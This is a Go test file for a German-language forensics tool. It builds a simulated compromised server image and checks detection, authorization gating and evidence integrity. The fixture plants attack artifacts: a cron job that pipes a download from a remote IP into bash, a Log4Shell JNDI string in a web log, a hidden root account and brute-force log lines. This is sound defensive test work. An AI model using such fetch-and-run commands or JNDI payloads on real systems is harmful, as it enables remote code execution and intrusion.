package dctrace

import (
	"bytes"
	"compress/gzip"
	"encoding/binary"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func testImage(t *testing.T) string {
	root := t.TempDir()
	w := func(rel, content string, mode os.FileMode) { writeFile(t, filepath.Join(root, rel), content, mode) }
	w("etc/hostname", "web01\n", 0o644)
	w("etc/passwd", "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/:/bin/sh\nwww:x:33:33::/:/bin/false\n", 0o644)
	w("etc/cron.d/update", "# curl http://harmlos | sh\n* * * * * root curl -s http://45.9.148.1/x | bash\n", 0o644)
	w("root/.ssh/authorized_keys", "ssh-ed25519 AAAA admin@firma\n", 0o600)
	w("tmp/.x/miner", "\x7fELF....", 0o644)
	w("tmp/notiz.txt", "harmlos", 0o644)
	w("var/log/nginx/access.log", "45.9.148.2 - - [28/Dec/2026:10:00:00 +0000] \"GET /?x=${jndi:ldap://a} HTTP/1.1\" 404 1\n"+
		"45.9.148.3 - - [28/Dec/2026:10:00:01 +0000] \"GET / HTTP/1.1\" 200 1\n", 0o644)
	var log strings.Builder
	for i := 0; i < 25; i++ {
		log.WriteString("Dec 28 10:00:00 web01 sshd[1]: Invalid user admin from 45.9.148.1 port 4\n")
		log.WriteString("Dec 28 10:00:00 web01 sshd[1]: Failed password for invalid user admin from 45.9.148.1 port 4 ssh2\n")
	}
	var gz bytes.Buffer
	zw := gzip.NewWriter(&gz)
	_, _ = zw.Write([]byte(log.String()))
	_ = zw.Close()
	w("var/log/auth.log.1.gz", gz.String(), 0o600)
	w("var/log/auth.log", "Dec 28 11:00:00 web01 sshd-session[2]: Accepted password for root from 45.9.148.1 port 5 ssh2\n", 0o600)
	return root
}

func TestForensicsNeedsAuthorization(t *testing.T) {
	c := newTestCase(t)
	if _, err := RunForensics(c, testImage(t), "web01", nil, ""); err == nil {
		t.Fatal("ran without authorization")
	}
	if len(c.Entries) != 1 {
		t.Fatal("refused run must not start")
	}
}

func TestForensicsOnImage(t *testing.T) {
	c := newTestCase(t)
	if err := c.Authorize(courtOrder(t, "web01"), ""); err != nil {
		t.Fatal(err)
	}
	root := testImage(t)
	outside := writeFile(t, filepath.Join(t.TempDir(), "geheim"), "45.9.148.9 vom Rechner des Ermittlers\n", 0o600)
	if err := os.Symlink(outside, filepath.Join(root, "var/log/link.log")); err != nil {
		t.Fatal(err)
	}
	name, err := SystemName(root)
	if err != nil || name != "web01" {
		t.Fatalf("name %q %v", name, err)
	}
	rep, err := RunForensics(c, root, name, []string{"../var/log/link.log"}, "")
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]Finding{}
	for _, f := range rep.Findings {
		got[f.Category] = f
	}
	for cat, want := range map[string]string{
		"konto": "toor", "autostart": "aus dem Netz", "ssh-schluessel": "admin@firma", "temp-programm": "ELF",
		"web-angriff": "Log4Shell", "ssh-brute-force": "25 fehlgeschlagene", "ssh-anmeldung": "25 Fehlversuche",
	} {
		if !strings.Contains(got[cat].Detail, want) {
			t.Errorf("%s: %+v", cat, got[cat])
		}
	}
	if len(rep.Findings) != 7 {
		t.Errorf("findings %+v", rep.Findings)
	}
	if rep.Findings[0].Severity != SevHigh || got["ssh-anmeldung"].Severity != SevHigh {
		t.Error("severity order")
	}
	if len(rep.RemoteIPs) != 2 || rep.RemoteIPs[0].IP != "45.9.148.1" {
		t.Errorf("remote %+v", rep.RemoteIPs)
	}
	if len(rep.Errors) != 1 || !strings.Contains(rep.Errors[0], "aus dem Abbild heraus") {
		t.Errorf("errors %v", rep.Errors)
	}
	for _, f := range rep.Files {
		if h, err := hashFile(filepath.Join(root, f.Path)); err != nil || h != f.SHA256 {
			t.Errorf("hash of %s", f.Path)
		}
	}
	if _, err := c.AddForensics(rep, ""); err != nil {
		t.Fatal(err)
	}
	p, err := c.WriteAuthorityReport("")
	if err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(p)
	if !strings.Contains(string(b), "Eintrag 3 der Beweiskette") || !strings.Contains(string(b), "Log4Shell") {
		t.Error("forensics missing in report")
	}
}

func TestForensicsRefusesCaseInsideImage(t *testing.T) {
	root := testImage(t)
	c, err := CreateCase(filepath.Join(root, "fall"), "x", "", "y")
	if err != nil {
		t.Fatal(err)
	}
	if err := c.Authorize(Authorization{Type: AuthOwner, System: "web01", GrantedBy: "y"}, ""); err != nil {
		t.Fatal(err)
	}
	if _, err := RunForensics(c, root, "web01", nil, ""); err == nil {
		t.Fatal("would write into the evidence image")
	}
}

func TestParseProcTCP(t *testing.T) {
	if binary.NativeEndian.Uint16([]byte{1, 0}) != 1 {
		t.Skip("Testdaten sind little-endian")
	}
	ip, port, inode, ok := parseProcTCP("0: 0100007F:1F90 0194092D:01BB 01 00000000:00000000 00:00000000 00000000 0 0 4242 1")
	if !ok || ip != "45.9.148.1" || port != 443 || inode != "4242" {
		t.Fatalf("%s %d %s %v", ip, port, inode, ok)
	}
	if _, _, _, ok := parseProcTCP("0: 0100007F:1F90 00000000:0000 0A 0:0 0:0 0 0 0 1 1"); ok {
		t.Fatal("listening socket counted as connection")
	}
}

func TestSuspiciousExe(t *testing.T) {
	for exe, want := range map[string]bool{"/usr/bin/bash": false, "": false, "/tmp/x": true,
		"/memfd:a (deleted)": true, "/usr/bin/x (deleted)": true, "/tmpfoo/x": false} {
		if (suspiciousExe(exe) != "") != want {
			t.Errorf("%q", exe)
		}
	}
}
